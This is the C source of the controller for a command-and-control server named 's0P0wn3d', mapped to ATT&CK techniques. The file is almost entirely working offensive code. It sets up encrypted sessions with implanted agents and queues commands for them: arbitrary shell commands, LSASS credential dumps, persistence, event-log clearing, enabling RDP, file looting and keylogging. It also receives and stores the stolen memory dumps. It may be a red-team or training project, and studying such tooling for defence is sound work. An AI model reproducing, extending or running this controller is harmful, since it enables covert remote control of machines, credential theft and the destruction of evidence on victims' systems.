/*
 * controller/main.c — s0P0wn3d C2 Server (M3)
 *
 * HTTP server on port 8080 with:
 *   - RSA-2048 key generation
 *   - Handshake endpoint
 *   - AES-256-CBC encrypted communication
 *   - Session management
 *   - Memory dump reception (POST /dump)
 *
 * CLI:
 *   <cmd>          → queue shell command
 *   creds          → trigger LSASS dump
 *   shell_stop     → stop persistent shell
 *   info           → get system info
 *   sessions       → list sessions
 *   status         → show crypto status
 *   quit           → exit
 *
 * ATT&CK: T1071.001, T1573, T1003.001
 */

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdarg.h>
#include <time.h>
#include <sys/stat.h>

#ifdef _WIN32
  #include <winsock2.h>
  #include <ws2tcpip.h>
  #include <direct.h>
  #pragma comment(lib, "ws2_32.lib")
#else
  #include <sys/socket.h>
  #include <sys/time.h>
  #include <netinet/in.h>
  #include <arpa/inet.h>
  #include <unistd.h>
  #include <pthread.h>
#endif

#include "../shared/protocol.h"
#include "../shared/http.h"
#include "../shared/crypto.h"
#include "../shared/cJSON.h"
#include "session.h"

/* ── Crypto state ──────────────────────────────────────────────────── */

typedef struct {
    char pub_pem[2048];
    char priv_pem[2048];
    char pub_pem_b64[3072];
    int  key_generated;
} crypto_state_t;

static crypto_state_t g_crypto;
static unsigned char session_keys[MAX_SESSIONS][AES_KEY_SIZE];
static int           session_key_set[MAX_SESSIONS];

/* ── Dump storage ──────────────────────────────────────────────────── */

#define DUMP_FILE_PREFIX "dumps/lsass_"
#define DUMP_FILE_SUFFIX ".bin"

/* ── Session log ──────────────────────────────────────────────────── */

static FILE *g_logfile = NULL;

static void log_open(void)
{
#ifdef _WIN32
    _mkdir("logs");
#else
    mkdir("logs", 0755);
#endif
    char filename[256];
    time_t now = time(NULL);
    struct tm *t = localtime(&now);
    snprintf(filename, sizeof(filename),
             "logs/session_%04d%02d%02d_%02d%02d%02d.log",
             t->tm_year + 1900, t->tm_mon + 1, t->tm_mday,
             t->tm_hour, t->tm_min, t->tm_sec);
    g_logfile = fopen(filename, "w");
    if (g_logfile)
        printf("[controller] logging to %s\n", filename);
}

static void log_write(const char *fmt, ...)
{
    if (!g_logfile) return;
    time_t now = time(NULL);
    struct tm *t = localtime(&now);
    fprintf(g_logfile, "[%02d:%02d:%02d] ",
            t->tm_hour, t->tm_min, t->tm_sec);
    va_list ap;
    va_start(ap, fmt);
    vfprintf(g_logfile, fmt, ap);
    va_end(ap);
    fflush(g_logfile);
}

static void log_close(void)
{
    if (g_logfile) { fclose(g_logfile); g_logfile = NULL; }
}

static int save_dump(const unsigned char *data, size_t data_len,
                     const char *session_id)
{
    /* Create dumps/ directory if needed */
#ifdef _WIN32
    _mkdir("dumps");
#else
    mkdir("dumps", 0755);
#endif

    char filename[256];
    time_t now = time(NULL);
    struct tm *tm_info = localtime(&now);
    char time_str[32];
    strftime(time_str, sizeof(time_str), "%Y%m%d_%H%M%S", tm_info);

    /* Truncate session ID for filename */
    char short_id[12];
    strncpy(short_id, session_id, 11);
    short_id[11] = '\0';

    snprintf(filename, sizeof(filename),
             DUMP_FILE_PREFIX "%s_%s" DUMP_FILE_SUFFIX,
             short_id, time_str);

    FILE *fp = fopen(filename, "wb");
    if (!fp) {
        fprintf(stderr, "[controller] failed to open %s for writing\n", filename);
        return -1;
    }

    size_t written = fwrite(data, 1, data_len, fp);
    fclose(fp);

    printf("[controller] dump saved: %s (%zu bytes)\n", filename, written);
    return (written == data_len) ? 0 : -1;
}

/* ── Crypto init ───────────────────────────────────────────────────── */

static int crypto_init(void)
{
    if (crypto_rsa_keygen(g_crypto.pub_pem, sizeof(g_crypto.pub_pem),
                          g_crypto.priv_pem, sizeof(g_crypto.priv_pem)) != 0) {
        fprintf(stderr, "[controller] RSA keygen failed\n");
        return -1;
    }

    if (crypto_base64_encode((const unsigned char *)g_crypto.pub_pem,
                             strlen(g_crypto.pub_pem),
                             g_crypto.pub_pem_b64,
                             sizeof(g_crypto.pub_pem_b64)) != 0) {
        fprintf(stderr, "[controller] base64 encode pubkey failed\n");
        return -1;
    }

    g_crypto.key_generated = 1;
    printf("[controller] RSA-2048 key pair generated\n");
    return 0;
}

static int store_session_key(const char *session_id,
                             const unsigned char *key, size_t key_len)
{
    if (key_len != AES_KEY_SIZE) return -1;
    for (int i = 0; i < MAX_SESSIONS; i++) {
        if (!session_key_set[i]) {
            memcpy(session_keys[i], key, AES_KEY_SIZE);
            session_key_set[i] = 1;
            (void)session_get_or_create(session_id);
            return i;
        }
    }
    return -1;
}

/* ── Command queue ─────────────────────────────────────────────────── */

typedef struct {
    char cmd[MAX_CMD_LEN];
    char args[MAX_ARGS_LEN];
    int  seq;
} queued_cmd_t;

#define CMD_QUEUE_SIZE 16

static queued_cmd_t cmd_queue[CMD_QUEUE_SIZE];
static int cmd_head = 0, cmd_tail = 0, cmd_count = 0;

static void queue_command(const char *cmd, const char *args, int seq)
{
    if (cmd_count >= CMD_QUEUE_SIZE) {
        fprintf(stderr, "[controller] queue full\n");
        return;
    }
    strncpy(cmd_queue[cmd_head].cmd, cmd, MAX_CMD_LEN - 1);
    strncpy(cmd_queue[cmd_head].args, args ? args : "", MAX_ARGS_LEN - 1);
    cmd_queue[cmd_head].seq = seq;
    cmd_head = (cmd_head + 1) % CMD_QUEUE_SIZE;
    cmd_count++;
    log_write("CMD> %s %s (seq %d)\n", cmd, args ? args : "", seq);
}

static int dequeue_command(queued_cmd_t *out)
{
    if (cmd_count == 0) return 0;
    *out = cmd_queue[cmd_tail];
    cmd_tail = (cmd_tail + 1) % CMD_QUEUE_SIZE;
    cmd_count--;
    return 1;
}

/* ── Encrypt/Decrypt helpers ───────────────────────────────────────── */

static int controller_encrypt(const unsigned char *key,
                              const unsigned char *plaintext, size_t plaintext_len,
                              char *out_b64, size_t out_b64_size)
{
    unsigned char encrypted[MAX_ENCRYPTED_LEN];
    size_t enc_len = 0;
    if (crypto_aes_encrypt(key, plaintext, plaintext_len,
                           encrypted, &enc_len) != 0)
        return -1;
    return crypto_base64_encode(encrypted, enc_len, out_b64, out_b64_size);
}

static int controller_decrypt(const unsigned char *key,
                              const char *b64_input,
                              unsigned char *out, size_t *out_len,
                              size_t out_size)
{
    (void)out_size;
    unsigned char decoded[MAX_ENCRYPTED_LEN];
    size_t dec_len = 0;
    if (crypto_base64_decode(b64_input, strlen(b64_input),
                             decoded, &dec_len) != 0)
        return -1;
    return crypto_aes_decrypt(key, decoded, dec_len, out, out_len);
}

/* ── Request handler ───────────────────────────────────────────────── */

static void handle_request(int client_fd, const char *client_addr)
{
    char buf[65536];
    size_t total = 0;

    /* Read until we have full headers + body */
    while (total < sizeof(buf) - 1) {
        int n = recv(client_fd, buf + total, sizeof(buf) - 1 - total, 0);
        if (n <= 0) break;
        total += (size_t)n;
        buf[total] = '\0';

        /* Check if we have the full request */
        char *hdr_end = strstr(buf, "\r\n\r\n");
        if (hdr_end) {
            char *cl = strstr(buf, "Content-Length: ");
            if (!cl) break;
            size_t content_len = (size_t)atol(cl + 16);
            size_t body_offset = (size_t)(hdr_end + 4 - buf);
            if (total >= body_offset + content_len) break;
        }
    }
    if (total == 0) return;

    http_request_t req;
    if (http_parse_request(buf, total, &req) != 0) {
        char resp[512];
        size_t len = http_build_response(resp, sizeof(resp), 400,
                                         "text/plain", "Bad Request");
        send(client_fd, resp, len, 0);
        return;
    }

    char response_body[32768];
    int status = 200;

    /* ── GET /key ──────────────────────────────────────────────────── */
    if (strcmp(req.method, "GET") == 0 && strcmp(req.path, EP_KEY) == 0) {
        snprintf(response_body, sizeof(response_body), "%s", g_crypto.pub_pem_b64);
        printf("[controller] %s -> GET /key\n", client_addr);
        log_write("HANDSHAKE> %s requested RSA public key\n", client_addr);

    /* ── POST /handshake ───────────────────────────────────────────── */
    } else if (strcmp(req.method, "POST") == 0 && strcmp(req.path, EP_HANDSHAKE) == 0) {
        unsigned char rsa_ciphertext[256];
        size_t rsa_ciphertext_len = 0;

        if (crypto_base64_decode(req.body, strlen(req.body),
                                 rsa_ciphertext, &rsa_ciphertext_len) != 0) {
            status = 400;
            snprintf(response_body, sizeof(response_body),
                     "{\"status\":\"error\",\"msg\":\"b64_decode_failed\"}");
        } else {
            unsigned char session_key[AES_KEY_SIZE];
            size_t session_key_len = 0;

            if (crypto_rsa_decrypt(g_crypto.priv_pem,
                                   rsa_ciphertext, rsa_ciphertext_len,
                                   session_key, &session_key_len) != 0) {
                status = 400;
                snprintf(response_body, sizeof(response_body),
                         "{\"status\":\"error\",\"msg\":\"rsa_decrypt_failed\"}");
            } else {
                int idx = store_session_key("pending", session_key, session_key_len);
                printf("[controller] %s -> POST /handshake (key idx=%d)\n", client_addr, idx);
                log_write("HANDSHAKE> %s session key established (idx=%d)\n", client_addr, idx);
                snprintf(response_body, sizeof(response_body), "{\"status\":\"ok\"}");
            }
        }

    /* ── GET /ping ─────────────────────────────────────────────────── */
    } else if (strcmp(req.method, "GET") == 0 && strcmp(req.path, EP_PING) == 0) {
        queued_cmd_t qcmd;
        if (dequeue_command(&qcmd)) {
            cJSON *root = cJSON_CreateObject();
            cJSON_AddStringToObject(root, "cmd", qcmd.cmd);
            cJSON_AddStringToObject(root, "args", qcmd.args);
            cJSON_AddNumberToObject(root, "seq", qcmd.seq);
            char *json_str = cJSON_PrintUnformatted(root);

            int key_idx = -1;
            for (int i = 0; i < MAX_SESSIONS; i++) {
                if (session_key_set[i]) { key_idx = i; break; }
            }

            if (key_idx >= 0) {
                controller_encrypt(session_keys[key_idx],
                                   (const unsigned char *)json_str, strlen(json_str),
                                   response_body, sizeof(response_body));
            } else {
                snprintf(response_body, sizeof(response_body),
                         "{\"cmd\":\"\",\"args\":\"\",\"seq\":0}");
            }

            free(json_str);
            cJSON_Delete(root);
            printf("[controller] %s -> GET /ping (cmd: \"%s\" seq: %d)\n",
                   client_addr, qcmd.cmd, qcmd.seq);
        } else {
            int key_idx = -1;
            for (int i = 0; i < MAX_SESSIONS; i++) {
                if (session_key_set[i]) { key_idx = i; break; }
            }
            if (key_idx >= 0) {
                const char *hb = "{\"cmd\":\"\",\"args\":\"\",\"seq\":0}";
                controller_encrypt(session_keys[key_idx],
                                   (const unsigned char *)hb, strlen(hb),
                                   response_body, sizeof(response_body));
            } else {
                snprintf(response_body, sizeof(response_body),
                         "{\"cmd\":\"\",\"args\":\"\",\"seq\":0}");
            }
        }

    /* ── POST /result ──────────────────────────────────────────────── */
    } else if (strcmp(req.method, "POST") == 0 && strcmp(req.path, EP_RESULT) == 0) {
        int key_idx = -1;
        for (int i = 0; i < MAX_SESSIONS; i++) {
            if (session_key_set[i]) { key_idx = i; break; }
        }

        unsigned char plaintext[MAX_OUTPUT_LEN];
        size_t plain_len = 0;

        if (key_idx >= 0 &&
            controller_decrypt(session_keys[key_idx], req.body,
                               plaintext, &plain_len, sizeof(plaintext)) == 0) {
            char json_str[MAX_OUTPUT_LEN];
            memcpy(json_str, plaintext, plain_len);
            json_str[plain_len] = '\0';

            cJSON *root = cJSON_Parse(json_str);
            if (root) {
                cJSON *out_json  = cJSON_GetObjectItem(root, "output");
                cJSON *sess_json = cJSON_GetObjectItem(root, "session");
                cJSON *seq_json  = cJSON_GetObjectItem(root, "seq");

                const char *output  = cJSON_IsString(out_json) ? out_json->valuestring : "";
                const char *session = cJSON_IsString(sess_json) ? sess_json->valuestring : "unknown";
                int seq = cJSON_IsNumber(seq_json) ? (int)seq_json->valuedouble : 0;

                session_touch(session);
                session_record(session, "(result)", output, seq);

                log_write("OUT< [session: %s, seq: %d]\n%s\n", session, seq, output);

                printf("[controller] %s -> POST /result [session: %s, seq: %d]\n",
                       client_addr, session, seq);
                printf("  +-- output ----------------------------------------\n");
                const char *p = output;
                while (*p) {
                    const char *nl = strchr(p, '\n');
                    size_t line_len = nl ? (size_t)(nl - p) : strlen(p);
                    if (line_len > 120) line_len = 120;
                    printf("  | %.*s\n", (int)line_len, p);
                    p = nl ? nl + 1 : p + line_len;
                }
                printf("  +-------------------------------------------------\n");
                cJSON_Delete(root);
            }
        } else {
            printf("[controller] %s -> POST /result [decrypt failed]\n", client_addr);
        }

        snprintf(response_body, sizeof(response_body), "{\"status\":\"ok\"}");

    /* ── POST /dump: Receive memory dump ───────────────────────────── */
    } else if (strcmp(req.method, "POST") == 0 && strcmp(req.path, EP_DUMP) == 0) {
        int key_idx = -1;
        for (int i = 0; i < MAX_SESSIONS; i++) {
            if (session_key_set[i]) { key_idx = i; break;
            }
        }

        if (key_idx >= 0) {
            /* Base64 decode */
            size_t b64_len = strlen(req.body);
            size_t decoded_max = (b64_len * 3 / 4) + 16;
            unsigned char *decoded = (unsigned char *)malloc(decoded_max);
            size_t decoded_len = 0;
            unsigned char *dump_buf = NULL;
            size_t dump_len = 0;

            if (decoded &&
                crypto_base64_decode(req.body, b64_len, decoded, &decoded_len) == 0) {
                dump_buf = (unsigned char *)malloc(decoded_len);
            }
            if (dump_buf &&
                crypto_aes_decrypt(session_keys[key_idx], decoded, decoded_len,
                                   dump_buf, &dump_len) == 0) {
                free(decoded);
                /* Save to file */
                if (save_dump(dump_buf, dump_len, "agent") == 0) {
                    printf("[controller] %s -> POST /dump: %zu bytes saved\n",
                           client_addr, dump_len);
                }
                snprintf(response_body, sizeof(response_body),
                         "{\"status\":\"ok\",\"bytes\":%zu}", dump_len);
            } else {
                free(decoded);
                status = 500;
                snprintf(response_body, sizeof(response_body),
                         "{\"status\":\"error\",\"msg\":\"decrypt_failed\"}");
            }
            free(dump_buf);
        } else {
            status = 500;
            snprintf(response_body, sizeof(response_body),
                     "{\"status\":\"error\",\"msg\":\"no_session_key\"}");
        }

    } else {
        status = 404;
        snprintf(response_body, sizeof(response_body), "{\"error\":\"not found\"}");
    }

    char resp[16384];
    size_t len = http_build_response(resp, sizeof(resp), status,
                                     "application/json", response_body);
    send(client_fd, resp, len, 0);
}

/* ── Server thread ────────────────────────────────────────────────── */

static int g_server_fd = -1;
static volatile int g_running = 1;

#ifdef _WIN32
static DWORD WINAPI server_thread(LPVOID arg)
#else
static void *server_thread(void *arg)
#endif
{
    (void)arg;
    while (g_running) {
        struct sockaddr_in client_addr;
        socklen_t client_len = sizeof(client_addr);
        int client_fd = accept(g_server_fd,
                               (struct sockaddr *)&client_addr, &client_len);
        if (client_fd >= 0) {
            char addr_str[INET_ADDRSTRLEN];
            inet_ntop(AF_INET, &client_addr.sin_addr, addr_str, sizeof(addr_str));
            handle_request(client_fd, addr_str);
#ifdef _WIN32
            closesocket(client_fd);
#else
            close(client_fd);
#endif
        }
    }
#ifdef _WIN32
    return 0;
#else
    return NULL;
#endif
}

/* ── CLI ───────────────────────────────────────────────────────────── */

static void print_help(void)
{
    printf("\n");
    printf("  Commands:\n");
    printf("    <cmd>              Queue shell command\n");
    printf("    creds              Trigger LSASS memory dump\n");
    printf("    persist            Enable persistence (Run key + Task)\n");
    printf("    unpersist          Remove persistence\n");
    printf("    watchdog           Install watchdog service\n");
    printf("    watchdog_stop      Uninstall watchdog service\n");
    printf("    clean_logs         Clean event log artifacts\n");
    printf("    rdp_on             Enable RDP on agent\n");
    printf("    rdp_off            Disable RDP on agent\n");
    printf("    loot [path]        Scan for interesting files\n");
    printf("    keylog_start       Start keylogger\n");
    printf("    keylog_stop        Stop keylogger\n");
    printf("    keylog_read        Read captured keystrokes\n");
    printf("    privesc            Scan for privilege escalation vectors\n");
    printf("    shell_stop         Stop the persistent shell\n");
    printf("    info               Get system info from agent\n");
    printf("    sessions           List active sessions\n");
    printf("    status             Show crypto/session status\n");
    printf("    quit               Exit\n");
    printf("\n");
}

/* ── Main ──────────────────────────────────────────────────────────── */

int main(void)
{
#ifdef _WIN32
    WSADATA wsa;
    WSAStartup(MAKEWORD(2, 2), &wsa);
#endif

    session_init();

    if (crypto_init() != 0)
        return 1;

    int server_fd = socket(AF_INET, SOCK_STREAM, 0);
    if (server_fd < 0) {
        perror("[controller] socket");
        return 1;
    }

    int opt = 1;
    setsockopt(server_fd, SOL_SOCKET, SO_REUSEADDR, (const char *)&opt, sizeof(opt));

    struct sockaddr_in addr;
    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_addr.s_addr = INADDR_ANY;
    addr.sin_port = htons(C2_PORT);

    if (bind(server_fd, (struct sockaddr *)&addr, sizeof(addr)) != 0) {
        perror("[controller] bind");
        return 1;
    }

    if (listen(server_fd, 5) != 0) {
        perror("[controller] listen");
        return 1;
    }

    /* Set accept timeout so server thread can check g_running */
#ifdef _WIN32
    DWORD timeout = 1000;
    setsockopt(server_fd, SOL_SOCKET, SO_RCVTIMEO, (const char *)&timeout, sizeof(timeout));
#else
    struct timeval tv = { 1, 0 };
    setsockopt(server_fd, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv));
#endif

    g_server_fd = server_fd;

    /* Start server thread */
#ifdef _WIN32
    CreateThread(NULL, 0, server_thread, NULL, 0, NULL);
#else
    pthread_t srv_thread;
    pthread_create(&srv_thread, NULL, server_thread, NULL);
    pthread_detach(srv_thread);
#endif

    log_open();

    printf("+==========================================================+\n");
    printf("|   s0P0wn3d C2 Controller -- M5 (Extended)                |\n");
    printf("+==========================================================+\n");
    printf("[controller] listening on 0.0.0.0:%d\n", C2_PORT);
    printf("[controller] crypto: RSA-2048-OAEP + AES-256-CBC\n");
    printf("[controller] creds:  LSASS dump -> dumps/lsass_*.bin\n");
    printf("[controller] logs:   logs/session_*.log (auto)\n");
    printf("[controller] type 'help' for commands\n\n");

    char line[MAX_CMD_LEN + MAX_ARGS_LEN];
    int running = 1;

    while (running) {
        printf("s0p0wn3d> ");
        fflush(stdout);

        if (!fgets(line, sizeof(line), stdin))
            break;

        line[strcspn(line, "\r\n")] = '\0';
        if (line[0] == '\0') continue;

        if (strcmp(line, "quit") == 0 || strcmp(line, "exit") == 0) {
            running = 0;
            break;
        }
        if (strcmp(line, "help") == 0 || strcmp(line, "?") == 0) {
            print_help();
            continue;
        }
        if (strcmp(line, "sessions") == 0) {
            session_list();
            continue;
        }
        if (strcmp(line, "status") == 0) {
            printf("[controller] RSA key: %s\n", g_crypto.key_generated ? "generated" : "missing");
            int keys = 0;
            for (int i = 0; i < MAX_SESSIONS; i++)
                if (session_key_set[i]) keys++;
            printf("[controller] Active session keys: %d\n", keys);
            continue;
        }
        if (strcmp(line, "creds") == 0) {
            session_t *s = session_first_active();
            if (s) {
                int seq = session_next_seq(s->id);
                queue_command(CMD_CREDS, "", seq);
                printf("[controller] queued: creds (LSASS dump) -> %s (seq %d)\n", s->id, seq);
            } else {
                queue_command(CMD_CREDS, "", 1);
                printf("[controller] queued: creds (LSASS dump) (no session yet)\n");
            }
            continue;
        }
        if (strcmp(line, "shell_stop") == 0) {
            session_t *s = session_first_active();
            if (s) {
                int seq = session_next_seq(s->id);
                queue_command(CMD_SHELL_STOP, "", seq);
                printf("[controller] queued: shell_stop (seq %d)\n", seq);
            } else {
                printf("[controller] no active session\n");
            }
            continue;
        }
        if (strcmp(line, "info") == 0) {
            session_t *s = session_first_active();
            if (s) {
                int seq = session_next_seq(s->id);
                queue_command(CMD_INFO, "", seq);
                printf("[controller] queued: info (seq %d)\n", seq);
            } else {
                printf("[controller] no active session\n");
            }
            continue;
        }
        if (strcmp(line, "persist") == 0) {
            session_t *s = session_first_active();
            int seq = s ? session_next_seq(s->id) : 1;
            queue_command(CMD_PERSIST, "", seq);
            printf("[controller] queued: persist (seq %d)\n", seq);
            continue;
        }
        if (strcmp(line, "unpersist") == 0) {
            session_t *s = session_first_active();
            int seq = s ? session_next_seq(s->id) : 1;
            queue_command(CMD_UNPERSIST, "", seq);
            printf("[controller] queued: unpersist (seq %d)\n", seq);
            continue;
        }
        if (strcmp(line, "watchdog") == 0) {
            session_t *s = session_first_active();
            int seq = s ? session_next_seq(s->id) : 1;
            queue_command(CMD_WATCHDOG, "", seq);
            printf("[controller] queued: watchdog install (seq %d)\n", seq);
            continue;
        }
        if (strcmp(line, "watchdog_stop") == 0) {
            session_t *s = session_first_active();
            int seq = s ? session_next_seq(s->id) : 1;
            queue_command(CMD_WATCHDOG_STOP, "", seq);
            printf("[controller] queued: watchdog uninstall (seq %d)\n", seq);
            continue;
        }
        if (strcmp(line, "clean_logs") == 0) {
            session_t *s = session_first_active();
            int seq = s ? session_next_seq(s->id) : 1;
            queue_command(CMD_CLEAN_LOGS, "", seq);
            printf("[controller] queued: clean_logs (seq %d)\n", seq);
            continue;
        }
        if (strcmp(line, "rdp_on") == 0) {
            session_t *s = session_first_active();
            int seq = s ? session_next_seq(s->id) : 1;
            queue_command(CMD_RDP_ON, "", seq);
            printf("[controller] queued: rdp_on (seq %d)\n", seq);
            continue;
        }
        if (strcmp(line, "rdp_off") == 0) {
            session_t *s = session_first_active();
            int seq = s ? session_next_seq(s->id) : 1;
            queue_command(CMD_RDP_OFF, "", seq);
            printf("[controller] queued: rdp_off (seq %d)\n", seq);
            continue;
        }
        if (strncmp(line, "loot", 4) == 0) {
            session_t *s = session_first_active();
            int seq = s ? session_next_seq(s->id) : 1;
            const char *path = (line[4] == ' ' && line[5]) ? line + 5 : "";
            queue_command(CMD_LOOT, path, seq);
            printf("[controller] queued: loot (seq %d)\n", seq);
            continue;
        }
        if (strcmp(line, "keylog_start") == 0) {
            session_t *s = session_first_active();
            int seq = s ? session_next_seq(s->id) : 1;
            queue_command(CMD_KEYLOG_START, "", seq);
            printf("[controller] queued: keylog_start (seq %d)\n", seq);
            continue;
        }
        if (strcmp(line, "keylog_stop") == 0) {
            session_t *s = session_first_active();
            int seq = s ? session_next_seq(s->id) : 1;
            queue_command(CMD_KEYLOG_STOP, "", seq);
            printf("[controller] queued: keylog_stop (seq %d)\n", seq);
            continue;
        }
        if (strcmp(line, "keylog_read") == 0) {
            session_t *s = session_first_active();
            int seq = s ? session_next_seq(s->id) : 1;
            queue_command(CMD_KEYLOG_READ, "", seq);
            printf("[controller] queued: keylog_read (seq %d)\n", seq);
            continue;
        }
        if (strcmp(line, "privesc") == 0) {
            session_t *s = session_first_active();
            int seq = s ? session_next_seq(s->id) : 1;
            queue_command(CMD_PRIVESC, "", seq);
            printf("[controller] queued: privesc (seq %d)\n", seq);
            continue;
        }

        /* Default: shell command */
        session_t *s = session_first_active();
        int seq = s ? session_next_seq(s->id) : 1;
        queue_command(CMD_SHELL, line, seq);
        printf("[controller] queued: shell \"%s\" (seq %d)\n", line, seq);
    }

    g_running = 0;

#ifdef _WIN32
    closesocket(server_fd);
    WSACleanup();
#else
    close(server_fd);
#endif

    log_close();
    printf("[controller] shutting down.\n");
    return 0;
}